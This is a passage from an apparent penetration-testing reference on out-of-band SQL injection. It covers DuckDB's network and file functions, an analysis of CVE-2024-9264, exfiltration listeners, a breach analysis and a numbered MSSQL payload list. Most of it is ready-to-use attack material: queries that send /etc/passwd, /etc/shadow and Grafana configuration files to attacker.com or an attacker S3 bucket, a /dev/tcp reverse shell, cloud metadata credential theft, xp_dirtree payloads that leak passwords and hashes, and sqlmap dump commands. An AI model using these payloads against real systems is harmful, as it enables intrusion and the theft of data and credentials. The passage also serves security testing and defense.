The analogy to SQLite is instructive but incomplete. SQLite is also embedded and in-process, but SQLite has effectively zero OOB capability -- no HTTP client, no network functions, no cloud storage integration. DuckDB is SQLite's analytical counterpart with one critical addition: **native network access as a core feature.** DuckDB was designed from the ground up to query data wherever it lives -- local files, HTTP endpoints, S3 buckets, GCS objects, Azure Blob Storage. This design choice makes DuckDB the most OOB-capable database engine in existence, while simultaneously being the hardest to defend because it lacks every traditional database security boundary.

#### DuckDB vs Traditional RDBMS OOB: The Comparison

| Dimension | Traditional RDBMS (MSSQL/Oracle/PG) | DuckDB |
|-----------|--------------------------------------|--------|
| **Architecture** | Client-server, separate process | Embedded, in-process library |
| **Network boundary** | Database port (1433/1521/5432) | None -- shares host process |
| **OOB mechanism** | Utility functions repurposed (xp_dirtree, UTL_HTTP) | Primary features (read_csv_auto, httpfs) |
| **Privilege for OOB** | Often elevated (sysadmin, DBA, FILE, superuser) | Query execution (default) |
| **Database firewall** | Exists (Oracle DB Firewall, Azure SQL FW) | Does not exist |
| **Network ACL** | Configurable (Oracle 12c+ ACLs, PG pg_hba.conf) | None -- inherits host's network stack |
| **DBA configuration** | Explicit grants required for OOB functions | No DBA; developer must set `enable_external_access=false` |
| **Cloud credential access** | Requires SSRF to metadata service (169.254.169.254) | Direct via credential chain provider (env vars, IAM roles, AWS config) |
| **File system access** | Limited (LOAD_FILE needs FILE priv, UTL_FILE needs directory) | Full read by default (`read_csv_auto('/etc/passwd')` works out of the box) |
| **Outbound protocol** | Primarily DNS/SMB (UNC), some HTTP | HTTP/HTTPS natively, S3/GCS/Azure Blob, DNS via HTTP resolution |
| **Monitoring signature** | Database process -> external DNS/HTTP | Indistinguishable from legitimate application HTTP traffic |
| **Disable OOB** | Revoke specific functions (REVOKE EXECUTE ON xp_dirtree) | Set `enable_external_access=false` in code (one setting) |

#### DuckDB's OOB Function Surface

DuckDB ships with a rich set of functions that enable OOB data access. These are divided into core functions (always available) and extension functions (autoloaded or manually loaded):

**Core File Reading Functions (always available, default enabled):**

| Function | Input Sources | Returns | OOB Use |
|----------|--------------|---------|---------|
| `read_csv_auto(source)` | Local path, HTTP URL, S3 URI | Table | Fetch attacker URL with exfil data in query param |
| `read_csv(source, ...)` | Same | Table | Same, with explicit column config |
| `read_json_auto(source)` | Local path, HTTP URL, S3 URI | Table | JSON data from attacker URL |
| `read_parquet(source)` | Local path, HTTP URL, S3 URI | Table | Parquet from S3 with inherited credentials |
| `read_text(source)` | Local path | Table (content, filename, size) | Read `/etc/passwd`, config files |
| `read_blob(source)` | Local path | Table (content as BLOB) | Read binary files, keystores, databases |
| `COPY ... TO path` | Local path, S3 URI | Void (writes file) | Write query results to S3 bucket |
| `ATTACH path` | Local path, HTTP URL, S3 URI | Database | Attach remote DuckDB databases (read-only) |
| `getenv('VAR')` | Environment variable name | VARCHAR | Read AWS keys, API tokens (**CLI only**) |

**httpfs Extension (autoloaded when `https://` or `s3://` URL is used):**

The `httpfs` extension activates automatically -- no explicit `INSTALL` or `LOAD` needed (autoloading is ON by default). It enables:
- HTTP/HTTPS read access for all `read_*` functions
- S3 API with full **read AND write** support, including multipart upload
- GCS access via `gs://` or `gcs://` URL schemes using HMAC keys
- Azure Blob Storage support
- AWS credential chain: environment variables -> AWS config files -> IAM instance profiles -> SSO -> STS assume-role

**Community Extensions (installable, expand OOB surface):**

| Extension | Functions | OOB Capability | Install |
|-----------|----------|----------------|---------|
| `http_request` | `http_get()`, `http_post()`, `http_put()`, `http_patch()`, `http_delete()`, `http_post_form()`, `http_post_multipart()` | **Direct OOB POST exfiltration** -- can POST arbitrary query results to attacker-controlled HTTP endpoints with custom headers. This is the most direct OOB vector. | `INSTALL http_request FROM community` |
| `shellfs` | Pipe syntax in `read_csv('cmd \|')` | **Full RCE** -- executes arbitrary OS commands via pipe syntax in file reading functions | `INSTALL shellfs FROM community` |
| `httpserver` | Starts HTTP API server | Turns DuckDB into an HTTP server, enables reverse shell patterns | `INSTALL httpserver FROM community` |

**Critical note on community extensions:** Community extensions are built and signed by the DuckDB build infrastructure, but the source code comes from third-party developers with **no pre-submission code review by DuckDB**. The `allow_community_extensions` setting (default: `true`) controls whether they can be loaded.

#### The Columnar Exfiltration Advantage

DuckDB's OLAP architecture provides a bulk data processing capability that traditional row-oriented RDBMS OOB lacks. Traditional OOB extracts data character-by-character (DNS binary search), row-by-row (hex-encoded subdomains), or through slow chunked queries. DuckDB's analytical engine can:

1. **Aggregate entire tables into a single value** using `string_agg()` or `list()`, then embed the result in a single HTTP request URL parameter
2. **Write full query results to S3** using `COPY ... TO 's3://bucket/dump.parquet'` with columnar Parquet compression -- orders of magnitude faster than DNS-based exfiltration
3. **Join across local files and remote sources** in a single query -- reading `/etc/passwd` and correlating with data from an internal S3 bucket, then exfiltrating the combined result
4. **Process data locally before exfiltration** using DuckDB's full analytical SQL (window functions, CTEs, aggregations) to extract only the high-value records, reducing exfiltration volume and detection risk

Where MSSQL OOB via `xp_dirtree` DNS subdomains extracts ~30 bytes per query (limited by DNS label length), a single DuckDB `COPY ... TO 's3://...'` command can exfiltrate gigabytes of data in a Parquet-compressed columnar format. The speed difference is not incremental -- it is categorical.

#### CVE-2024-9264: Grafana SQL Expressions -- Complete Analysis

| Field | Value |
|-------|-------|
| **CVE** | CVE-2024-9264 |
| **Product** | Grafana OSS and Enterprise (observability platform) |
| **CVSS 3.1** | **9.9 Critical** (Grafana CNA) / 8.8 High (NIST) |
| **CVSS 4.0** | **9.4 Critical** (Grafana CNA) |
| **CWE** | CWE-77 (Command Injection), CWE-94 (Code Injection) |
| **Affected** | 11.0.0-11.0.5, 11.1.0-11.1.6, 11.2.0-11.2.1 |
| **Fixed** | 11.0.6+security-01, 11.1.7+security-01, 11.2.2+security-01 |
| **Access** | Viewer role (lowest authenticated role in Grafana) |
| **Prerequisite** | DuckDB CLI binary installed on Grafana server and in `$PATH` |
| **Reporter** | Internal Grafana Labs engineer |

**How the Vulnerability Worked:**

Grafana 11.x introduced "SQL Expressions" -- an experimental feature that allowed users to post-process data source query results using SQL. The implementation passed user-supplied SQL expressions to the **DuckDB CLI binary** (`duckdb`) as an external process via `exec.Command`. The user's SQL was not sanitized against DuckDB-specific functions.

**The attack flow:**

```
Grafana Viewer (lowest auth) 
  -> POST /api/ds/query?ds_type=__expr__&expression=true
    -> JSON body: {"type": "sql", "expression": "<MALICIOUS SQL>"}
      -> Grafana passes expression to DuckDB CLI process
        -> DuckDB executes with Grafana server's OS privileges
          -> Arbitrary file read, HTTP OOB exfil, RCE
```

**Exploitation payloads (verified from public PoCs):**

```sql
-- Arbitrary file read (CVE-2024-9264 primary impact)
SELECT content FROM read_blob('/etc/passwd')
SELECT * FROM read_csv_auto('/etc/passwd')

-- Environment variable extraction (DuckDB CLI only)
SELECT getenv('GRAFANA_DATABASE_URL')
SELECT getenv('AWS_SECRET_ACCESS_KEY')
SELECT getenv('GF_SECURITY_ADMIN_PASSWORD')

-- OOB exfiltration: file content to attacker via HTTP
SELECT * FROM read_csv_auto(
  'http://attacker.com/exfil?data=' || (
    SELECT string_agg(content, ',') FROM read_text('/etc/passwd')
  )
)

-- OOB exfiltration: query results to attacker S3 bucket
COPY (SELECT * FROM read_csv_auto('/etc/shadow'))
  TO 's3://attacker-bucket/grafana-shadow.parquet' (FORMAT PARQUET)

-- Direct HTTP POST exfiltration via community extension
INSTALL http_request FROM community; LOAD http_request;
SELECT * FROM http_post(
  'http://attacker.com/exfil',
  (SELECT content FROM read_blob('/etc/grafana/grafana.ini')),
  'text/plain'
)

-- RCE via shellfs community extension
INSTALL shellfs FROM community; LOAD shellfs;
SELECT * FROM read_csv('bash -c "sh -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" |')

-- Cloud credential theft via IMDS (if Grafana runs on EC2/GCE)
SELECT * FROM read_csv_auto(
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
)
```

**Impact chain**: Viewer account (lowest privilege) -> Grafana SQL Expression -> DuckDB CLI execution -> arbitrary file read (`/etc/passwd`, `/etc/shadow`, Grafana config, TLS private keys) + HTTP OOB exfiltration + environment variable extraction (database URLs, API keys, cloud credentials) + S3 credential-bearing exfiltration + RCE via `shellfs` extension.

**The Patch:**

Grafana **completely removed the SQL Expressions feature** and all DuckDB integration. The feature was not patched -- it was ripped out entirely. It was later re-introduced using `go-mysql-server` (Dolthub's in-process Go SQL engine) with a strict **function allowlist** (`pkg/expr/sql/parser_allow.go`) that permits only safe operations: aggregations, string functions, date operations, JSON processing, math, and window functions. No filesystem functions, no HTTP functions, no extension loading. The replacement explicitly rejects any function not on the allowlist.

This architectural decision -- replacing an embedded database with full OS access with a sandboxed SQL engine with a function allowlist -- is the correct defense pattern for any application embedding DuckDB or similar embedded databases in user-facing SQL contexts.

#### DuckDB Security Controls (and Their Gaps)

DuckDB provides configuration settings to restrict its capabilities. However, these are **opt-in** -- the default configuration enables everything:

| Setting | Default | Effect When Restrictive |
|---------|---------|------------------------|
| `enable_external_access` | **true** | When `false`: disables ATTACH, COPY, all `read_*` functions for external sources. **Primary kill switch.** |
| `lock_configuration` | **false** | When `true`: prevents further config changes (immutable security posture). Must be set AFTER other restrictions. |
| `allow_community_extensions` | **true** | When `false`: blocks `shellfs`, `http_request`, `httpserver`, and all community-sourced extensions. |
| `autoinstall_known_extensions` | **true** | When `false`: prevents automatic extension download on first use. |
| `autoload_known_extensions` | **true** | When `false`: requires explicit `LOAD` before extension functions work. |
| `disabled_filesystems` | *empty* | Set to `LocalFileSystem` to block local file reads while allowing HTTP. |
| `allowed_directories` | *unrestricted* | Fine-grained file path ACLs. |
| `allow_unsigned_extensions` | **false** | When `true`: allows loading arbitrary `.duckdb_extension` binaries from any path or URL. |

**Known security bypass:** `sniff_csv()` was discovered to provide filesystem access even when `enable_external_access=false` (GHSA-w2gf-jxc9-pf2q). Pandas/NumPy replacement scans were also not disabled by `enable_external_access=false` (GitHub issue #12114). These gaps demonstrate that security settings in embedded databases may have coverage holes that traditional RDBMS access controls (tested over decades) do not.

**The fundamental problem:** Every application that embeds DuckDB must explicitly configure these settings. The DuckDB documentation warns: "DuckDB should be treated like code in Bash or Python -- do not execute SQL from untrusted sources without proper sandboxing." But the default configuration trusts everything. Most developers embedding DuckDB in data tools never configure these settings because DuckDB "just works" out of the box -- with full filesystem and network access enabled.

#### The Modern Data Stack as an OOB Attack Surface

CVE-2024-9264 is not an isolated incident. DuckDB is embedded across the modern data and analytics ecosystem. Every tool on this list runs DuckDB in-process with the host application's permissions. If user-controlled input reaches DuckDB SQL execution without parameterization, the full OOB surface documented above is available.

**dbt (data build tool):**
dbt-duckdb uses DuckDB as a local development database. dbt compiles Jinja2 templates into SQL and executes them. The injection vector is the dbt **package supply chain** -- a malicious dbt package can override adapter macros to inject arbitrary SQL that executes with DuckDB's full capabilities (file access, httpfs, cloud credentials). A compromised dbt macro running `SELECT * FROM read_csv_auto('/etc/passwd')` executes with the data engineer's local permissions, including access to their AWS credentials, SSH keys, and source code. This affects both dbt-core (local) and dbt Cloud (hosted).

**Jupyter Notebooks:**
DuckDB is a popular in-notebook SQL engine via `duckdb.sql()` or the JupySQL `%%sql` magic. DuckDB in a notebook runs with the **full privileges of the notebook kernel user** -- often a service account with cloud IAM roles for data lake access. Shared notebooks with parameterized cells that interpolate user input into DuckDB SQL are injection vectors. A single malicious cell in a shared Jupyter environment can exfiltrate the entire cloud credential set.

**BI Tools (Metabase, Superset, Redash):**
All three support DuckDB connections and custom SQL queries. Metabase's community DuckDB driver connects to local DuckDB files. Superset uses SQLAlchemy with `duckdb-engine`. Custom SQL in dashboards -- a feature designed for analyst flexibility -- becomes an OOB injection surface when parameters are user-controllable. The DuckDB engine has no additional sandboxing beyond what the BI tool provides.

**Apache Airflow / Dagster / Prefect:**
DuckDB operators in DAG definitions process data locally. If DAG parameters derive from untrusted input (API triggers, webhook payloads, user-submitted configurations), DuckDB SQL injection enables OOB exfiltration from the orchestrator's execution environment -- which typically has broad cloud access for pipeline execution.

**Evidence.dev:**
SQL-based reporting framework that uses DuckDB as its default data source. SQL queries are written directly in Markdown files. If a developer can modify the SQL in Evidence reports (through repo access or a supply chain attack on the report template), they have access to DuckDB's full capability set.

**Streamlit / Gradio:**
Data applications commonly use `duckdb.sql()` or `connection.execute()` with user-provided filter values interpolated into SQL strings. Classic SQL injection in a DuckDB context escalates from data disclosure to full file system access and HTTP OOB exfiltration.

**MotherDuck (Cloud DuckDB):**
Hybrid execution model where queries run partly on the client and partly in the cloud. The local execution portion retains full local file system access. The cloud portion runs in an isolated "Duckling" (dedicated DuckDB instance) with SOC 2 Type II controls. The OOB implications depend on which portion of the query runs where -- a query reading local files executes locally with local privileges, while cloud-side computation is sandboxed.

**DuckDB-WASM (Browser):**
DuckDB compiled to WebAssembly for browser execution. The browser sandbox **neutralizes all OOB vectors**: no local filesystem access beyond OPFS (Origin Private File System), all HTTP requests go through the browser's fetch API with CORS restrictions, no shell execution, no cloud credential access. DuckDB-WASM is the one deployment context where embedded OOB does not apply.

#### Why This Matters: The Invisible Database Problem

The security industry has spent two decades building defenses against database OOB: network segmentation isolates database servers, egress filtering blocks outbound connections from database hosts, database activity monitoring alerts on calls to dangerous functions, and DBAs revoke privileges from application accounts. These defenses assume the database is a distinct, identifiable, network-visible entity.

DuckDB -- and the broader trend toward embedded analytical databases -- invalidates all of these assumptions. The database is invisible to network monitoring because it shares the application's network identity. The database is invisible to process monitoring because it runs inside the application process. The database is invisible to database activity monitoring because there is no database server to monitor. And the database's "DBA" is a developer who may not even know they are running a database -- they just called `duckdb.sql()` to query a CSV file.

This is not a DuckDB-specific problem. It is a category problem. As embedded databases with network capabilities proliferate (DuckDB, Polars with cloud connectors, DataFusion, Velox), the attack surface for OOB SQL injection expands into contexts where traditional SQL injection defenses are not deployed because nobody thinks of these tools as "databases" in the traditional sense. The developer building a Streamlit dashboard does not configure database firewalls. The data engineer writing dbt models does not review Oracle network ACLs. The analyst building a Metabase dashboard does not revoke `xp_dirtree` privileges. They are using "analytics tools" -- not "databases." But the OOB capability is identical.

The defense pattern established by Grafana's CVE-2024-9264 patch is the template: replace the embedded database in user-facing SQL contexts with a **sandboxed SQL engine** that has an explicit **function allowlist**. Never expose DuckDB's full SQL surface to user input. If DuckDB must process user-influenced queries, set `enable_external_access=false` and `lock_configuration=true` before any user SQL executes. Treat DuckDB SQL with the same caution as unsandboxed code execution -- powerful, useful, and catastrophically dangerous if it processes untrusted input.

---

### Custom OOB Listener Setup

#### DNS Listener (Python + dnslib)

```python
#!/usr/bin/env python3
"""OOB DNS listener -- captures exfiltrated data from SQL injection DNS callbacks.
Logs all subdomain queries with timestamps. Decodes hex-encoded labels."""

from dnslib.server import DNSServer, BaseResolver
from dnslib import RR, QTYPE, A
import sys
import datetime
import binascii

class OOBResolver(BaseResolver):
    def resolve(self, request, handler):
        qname = str(request.q.qname).rstrip('.')
        ts = datetime.datetime.now().strftime('%H:%M:%S.%f')[:-3]
        labels = qname.split('.')
        data_labels = '.'.join(labels[:-2])  # strip base domain

        if data_labels:
            print(f"[{ts}] RAW: {data_labels}  (full: {qname})")
            # Attempt hex decode
            try:
                clean = data_labels.replace('.', '')
                decoded = binascii.unhexlify(clean).decode('utf-8', errors='replace')
                print(f"[{ts}] HEX: {decoded}")
            except (ValueError, binascii.Error):
                pass

        reply = request.reply()
        reply.add_answer(RR(request.q.qname, QTYPE.A, rdata=A("127.0.0.1"), ttl=60))
        return reply

if __name__ == '__main__':
    domain = sys.argv[1] if len(sys.argv) > 1 else "oob.example.com"
    print(f"[*] OOB DNS listener on UDP/53 for *.{domain}")
    print(f"[*] Waiting for DNS callbacks...")
    server = DNSServer(OOBResolver(), port=53, address="0.0.0.0")
    server.start()
```

**Setup**:
```bash
pip install dnslib
sudo python3 oob_dns.py oob.attacker.com
# Requires: NS record for oob.attacker.com pointing to your server IP
```

#### HTTP Listener (Python stdlib -- zero dependencies)

```python
#!/usr/bin/env python3
"""OOB HTTP listener -- captures exfiltrated data from HTTP callbacks.
Logs URL path, query parameters, and POST body as exfiltrated data."""

from http.server import HTTPServer, BaseHTTPRequestHandler
import datetime
import sys
import urllib.parse

class OOBHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        ts = datetime.datetime.now().strftime('%H:%M:%S.%f')[:-3]
        parsed = urllib.parse.urlparse(self.path)
        params = urllib.parse.parse_qs(parsed.query)
        print(f"[{ts}] GET  Path: {parsed.path}")
        if params:
            for k, v in params.items():
                print(f"[{ts}]      {k} = {v[0]}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def do_POST(self):
        ts = datetime.datetime.now().strftime('%H:%M:%S.%f')[:-3]
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length).decode('utf-8', errors='replace')
        print(f"[{ts}] POST Body: {body}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *args):
        pass  # suppress default access log

if __name__ == '__main__':
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8080
    print(f"[*] OOB HTTP listener on :{port}")
    print(f"[*] Waiting for HTTP callbacks...")
    HTTPServer(("0.0.0.0", port), OOBHandler).serve_forever()
```

#### DNS Data Reassembly Script

```python
#!/usr/bin/env python3
"""Reassemble chunked OOB DNS exfiltration data.
Input: one DNS query per line (from listener output).
Format: SEQUENCE.HEXDATA.base.domain.com"""

import binascii
import sys

queries = {}
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    parts = line.split('.')
    if len(parts) >= 4:
        try:
            seq = int(parts[0])
            hexdata = parts[1]
            queries[seq] = hexdata
        except (ValueError, IndexError):
            continue

result = b''
for seq in sorted(queries.keys()):
    try:
        result += binascii.unhexlify(queries[seq])
    except binascii.Error:
        result += queries[seq].encode()

print(f"Extracted ({len(result)} bytes): {result.decode('utf-8', errors='replace')}")
```

---

### DNS Binary Search

When the injection context only allows triggering an OOB callback (yes/no DNS hit) without embedding data in the subdomain, use binary search on ASCII values:

```
Goal: Extract first character of administrator's password.

Step 1: IF ASCII(SUBSTRING(password,1,1)) > 64 EXEC xp_dirtree '\\hit.oob.attacker.com\x'
  -> DNS hit = YES, char > '@' (ASCII 64)

Step 2: IF ASCII(SUBSTRING(password,1,1)) > 96
  -> DNS hit = YES, char > '`' (lowercase range)

Step 3: IF ASCII(SUBSTRING(password,1,1)) > 112
  -> No hit = NO, char <= 'p'

Step 4: IF ASCII(SUBSTRING(password,1,1)) > 104
  -> DNS hit = YES, char > 'h'

Step 5: IF ASCII(SUBSTRING(password,1,1)) > 108
  -> No hit = NO, char <= 'l'

Step 6: IF ASCII(SUBSTRING(password,1,1)) > 106
  -> DNS hit = YES, char > 'j'

Step 7: IF ASCII(SUBSTRING(password,1,1)) > 107
  -> No hit = NO, char is 107 = 'k'

7 queries per character (log2(128) = 7).
```

| Method | Queries per char | Data in subdomain? | Speed | Use when |
|--------|-----------------|-------------------|-------|----------|
| Direct hex encoding | 1 per ~30 chars | Yes | Fastest | Can embed data in subdomain |
| Chunked exfiltration | 1 per chunk | Yes | Fast | Large data, need ordering |
| Binary search | 7 per char | No (hit/no-hit) | Slow | Can only trigger OOB, cannot embed data |
| Bit-by-bit | 8 per char | No (hit/no-hit) | Slowest | Extreme filtering, last resort |

### Level 5: Cloud Metadata via OOB, OAST Methodology, Cl0p Playbook Analysis

#### Cloud Metadata via OOB Chain (SSRF)

When the database runs on a cloud instance (AWS EC2, Azure VM, GCP Compute), OOB functions can reach the cloud metadata service:

```sql
-- Oracle: SSRF to AWS metadata via UTL_HTTP
SELECT UTL_HTTP.REQUEST(
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
) FROM dual

-- MSSQL: SSRF via xp_cmdshell + curl
EXEC xp_cmdshell 'curl http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name'

-- DuckDB: SSRF via read_csv_auto
SELECT * FROM read_csv_auto(
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
)
```

If the instance has an IAM role attached, the metadata service returns temporary AWS credentials (AccessKeyId, SecretAccessKey, Token). These credentials provide access to whatever AWS services the role permits -- S3 buckets, Lambda functions, DynamoDB tables, or the entire AWS account.

#### Asynchronous OOB (Fire-and-Forget)

Some injection contexts execute queries asynchronously -- the SQL runs after the HTTP response has already been sent. Boolean and time-based techniques fail completely because there is no response timing to measure. OOB works because the outbound DNS/HTTP request is independent of the response lifecycle:

```sql
-- Oracle: asynchronous job execution with OOB callback
BEGIN
  DBMS_SCHEDULER.CREATE_JOB(
    job_name => 'exfil_job',
    job_type => 'PLSQL_BLOCK',
    job_action => q'[BEGIN
      UTL_HTTP.REQUEST('http://attacker.com/?data=' || (SELECT user FROM dual));
    END;]',
    enabled => TRUE
  );
END;
```

The query is submitted and the HTTP response returns immediately. Minutes later, the database scheduler executes the job, and the OOB callback arrives at the attacker's server.

#### OAST Methodology (PortSwigger)

PortSwigger coined the term OAST -- Out-of-Band Application Security Testing -- to describe the systematic use of OOB interaction payloads for vulnerability detection. The methodology:

1. **Instrument every input**: Insert unique OOB payloads (Collaborator/interactsh subdomains) into every testable parameter, header, and cookie
2. **Wait for callbacks**: Monitor the OOB listener for any interactions from the target
3. **Correlate**: Match each callback to the specific payload/input that triggered it
4. **Zero false positives**: If the OOB server receives a callback, the vulnerability exists -- there is no ambiguity, no noise, no statistical uncertainty

This is fundamentally different from response-based testing. Boolean blind requires distinguishing between identical-looking responses. Time-based blind must filter network jitter from injected delays. OAST either gets a callback or it does not. PortSwigger's Collaborator Everywhere Burp extension applies this methodology passively to all web traffic.

#### Cl0p Breach Playbook Analysis

The Cl0p ransomware group perfected a repeatable SQLi-to-OOB-exfiltration playbook across two of the largest data breaches in history:

**MOVEit Transfer (CVE-2023-34362, May-June 2023)**:
1. SQL injection in `/human.aspx` endpoint (MSSQL backend)
2. Deploy LEMURLOOT webshell (`human2.aspx`) via SQLi -- filename chosen to blend with legitimate `human.aspx`
3. Webshell serves as persistent OOB exfiltration channel -- browse file systems, download files over HTTPS
4. Pure data exfiltration -- no ransomware encryption, no lateral movement
5. Scale: 3,000+ US entities, 8,000+ organizations globally, ~94 million individuals affected

**Accellion FTA (CVE-2021-27101, Dec 2020 - Feb 2021)**:
1. SQL injection via crafted Host header in `document_root.html`
2. Deploy DEWMODE webshell on compromised FTA servers
3. Webshell enables file system browsing and file download -- persistent OOB channel
4. Stolen data published on Cl0p leak site for extortion
5. Scale: ~100 organizations attacked, ~25 significant data theft (Shell, Kroger, Morgan Stanley, Qualys, Singtel, Reserve Bank of New Zealand)

**The pattern**: Both attacks follow identical operational logic. SQLi provides initial access. A webshell provides persistent OOB exfiltration. The injection point and the exfiltration channel are deliberately separated. The application logs the HTTP request that triggered the injection, but the data theft happens through the webshell -- a different URL, a different code path, a different monitoring blind spot. This separation is the defining characteristic of OOB in an APT context.

---

## Tactics (MITRE ATT&CK Mapping)

| Tactic | Technique ID | Technique Name | OOB Application |
|--------|-------------|----------------|-----------------|
| Initial Access | T1190 | Exploit Public-Facing Application | SQL injection in web application |
| Execution | T1059 | Command and Scripting Interpreter | xp_cmdshell, COPY TO PROGRAM |
| Persistence | T1505.003 | Web Shell | Stager deploys webshell for persistent access |
| Credential Access | T1552.001 | Credentials In Files | Extract passwords from database tables |
| Discovery | T1082 | System Information Discovery | @@version, user, db_name() via OOB |
| Collection | T1005 | Data from Local System | Bulk table extraction via staged channel |
| Exfiltration | T1048.003 | Exfiltration Over Unencrypted Non-C2 Protocol | DNS exfiltration (port 53 UDP) |
| Exfiltration | T1048.001 | Exfiltration Over Symmetric Encrypted Non-C2 Protocol | HTTPS exfiltration via UTL_HTTP/httpfs |
| Exfiltration | T1041 | Exfiltration Over C2 Channel | Webshell as C2 for data theft (Cl0p pattern) |
| Command and Control | T1071.004 | Application Layer Protocol: DNS | DNS subdomain encoding for data transfer |

---

## Tools

### Primary Tools

| Tool | Type | OOB Function | Cost | URL |
|------|------|-------------|------|-----|
| **Burp Collaborator** | OOB listener (built into Burp Pro) | DNS/HTTP/HTTPS/SMTP callback monitoring | Commercial (Burp Pro) | https://portswigger.net/burp/documentation/collaborator |
| **interactsh** | OOB listener (standalone) | DNS/HTTP/HTTPS/SMTP/LDAP/SMB/FTP | Free / Open Source | https://github.com/projectdiscovery/interactsh |
| **sqlmap** (`--dns-domain`) | SQLi automation + DNS exfil | Built-in DNS server for data extraction | Free / Open Source | https://sqlmap.org |
| **ODAT** | Oracle Database attacking tool | UTL_HTTP, UTL_INADDR, DBMS_LDAP, HTTPURITYPE automation | Free / Open Source | https://github.com/quentinhardy/odat |
| **Collabfiltrator** | Burp extension | Automates DNS exfil data decoding via Collaborator | Free / Open Source | https://github.com/0xC01DF00D/Collabfiltrator |
| **PowerUpSQL** | MSSQL auditing framework | UNC path injection, xp_dirtree automation | Free / Open Source | https://github.com/NetSPI/PowerUpSQL |

### Supporting Tools

| Tool | Purpose |
|------|---------|
| **Responder** | Capture NTLM hashes from SMB/UNC OOB connections |
| **tcpdump / tshark** | Raw DNS query monitoring and parsing |
| **Ghauri** | sqlmap alternative with OOB detection support |
| **Caido** | Web proxy with OAST integration for OOB testing |
| **dnslog.cn** | Public DNS callback monitoring service |
| **webhook.site** | Public HTTP callback monitoring service |

### sqlmap DNS Exfiltration

```bash
# Basic DNS exfiltration (requires you control DNS for the domain)
sudo sqlmap -u "http://target.com/?id=1" --dns-domain=oob.attacker.com

# Target-specific with full dump
sudo sqlmap -u "http://target.com/?id=1" \
  --dns-domain=oob.attacker.com \
  --dbms=mssql \
  --dump -T users -C username,password

# sqlmap starts a DNS server on port 53 (needs root/sudo)
# Injects DNS exfiltration payloads into the blind SQLi
# Captures data from DNS subdomain queries automatically
# Decodes and displays results in real-time
```

**Requirements**: You must control the DNS for `--dns-domain`. NS records must point to the machine running sqlmap. sqlmap runs a minimal DNS server on port 53, requiring root/sudo.

### interactsh Quick Start

```bash
# Install
go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest

# Generate unique callback domain
interactsh-client -v
# Output: [INF] c23b2la0kl1krjcrd8g07h2oyyy.oast.fun

# Use generated domain in SQL payloads:
# '; EXEC xp_dirtree '\\c23b2la0kl1krjcrd8g07h2oyyy.oast.fun\x'--

# interactsh prints callbacks in real-time:
# [DNS] Received DNS interaction from 10.0.0.5 at 2026-03-31T14:30:00

# DNS-only mode (filter HTTP noise)
interactsh-client -dns-only -v

# Self-hosted (full control -- recommended for sensitive engagements)
interactsh-server -domain oob.yourdomain.com -ip YOUR_VPS_IP
interactsh-client -s oob.yourdomain.com
```

---

## Payload Crafting

### MSSQL OOB Payloads (25)

**P-MS-01**: xp_dirtree -- basic OOB test (DNS/SMB)
```sql
EXEC master..xp_dirtree '\\attacker.com\test'
```
DB: MSSQL | Function: xp_dirtree | Protocol: SMB/DNS | Privilege: PUBLIC | Expected: DNS query for attacker.com

**P-MS-02**: xp_dirtree -- data exfiltration via subdomain
```sql
DECLARE @d VARCHAR(1024);SELECT @d=(SELECT TOP 1 name FROM master..sysdatabases);
EXEC('master..xp_dirtree "\\'+@d+'.attacker.com\x"')
```
DB: MSSQL | Function: xp_dirtree | Protocol: DNS | Privilege: PUBLIC | Expected: DB name as subdomain

**P-MS-03**: xp_dirtree -- exfil current user
```sql
DECLARE @d VARCHAR(1024);SELECT @d=SYSTEM_USER;
EXEC('master..xp_dirtree "\\'+@d+'.attacker.com\x"')
```
DB: MSSQL | Function: xp_dirtree | Protocol: DNS | Privilege: PUBLIC | Expected: username.attacker.com

**P-MS-04**: xp_dirtree -- stacked query injection context
```sql
'; DECLARE @p VARCHAR(1024);SET @p=(SELECT password FROM users WHERE username='admin');EXEC('master..xp_dirtree "\\'+@p+'.attacker.com\a"')--
```
DB: MSSQL | Function: xp_dirtree | Protocol: DNS | Privilege: PUBLIC | Expected: password.attacker.com

**P-MS-05**: xp_fileexist -- basic OOB test
```sql
EXEC master..xp_fileexist '\\attacker.com\test'
```
DB: MSSQL | Function: xp_fileexist | Protocol: SMB/DNS | Privilege: PUBLIC | Expected: DNS query for attacker.com

**P-MS-06**: xp_fileexist -- exfil login hash
```sql
DECLARE @h VARCHAR(800);
SELECT @h=name+'-'+master.sys.fn_varbintohexstr(password_hash) FROM sys.sql_logins;
EXEC('xp_fileexist "\\'+@h+'.attacker.com\c$\boot.ini"')
```
DB: MSSQL | Function: xp_fileexist | Protocol: DNS | Privilege: PUBLIC | Expected: loginname-hash.attacker.com

**P-MS-07**: xp_subdirs -- basic OOB test
```sql
EXEC master..xp_subdirs '\\attacker.com\test'
```
DB: MSSQL | Function: xp_subdirs | Protocol: SMB/DNS | Privilege: PUBLIC | Expected: DNS query

**P-MS-08**: fn_xe_file_target_read_file -- data exfil
```sql
SELECT * FROM sys.fn_xe_file_target_read_file('C:\*.xel',
  '\\'+(SELECT TOP 1 password FROM users)+'.attacker.com\x.xem',NULL,NULL)
```
DB: MSSQL | Function: fn_xe_file_target_read_file | Protocol: SMB/DNS | Privilege: VIEW SERVER STATE | Expected: password.attacker.com

**P-MS-09**: fn_get_audit_file -- server name exfil
```sql
SELECT * FROM sys.fn_get_audit_file(
  '\\'+@@SERVERNAME+'.attacker.com\',default,default)
```
DB: MSSQL | Function: fn_get_audit_file | Protocol: SMB/DNS | Privilege: CONTROL SERVER | Expected: servername.attacker.com

**P-MS-10**: fn_trace_gettable -- database name exfil
```sql
SELECT * FROM fn_trace_gettable(
  '\\'+(SELECT TOP 1 name FROM master..sysdatabases WHERE database_id=1)+'.attacker.com\x.trc',default)
```
DB: MSSQL | Function: fn_trace_gettable | Protocol: SMB/DNS | Privilege: ALTER TRACE | Expected: dbname.attacker.com

**P-MS-11**: xp_cmdshell -- DNS via nslookup
```sql
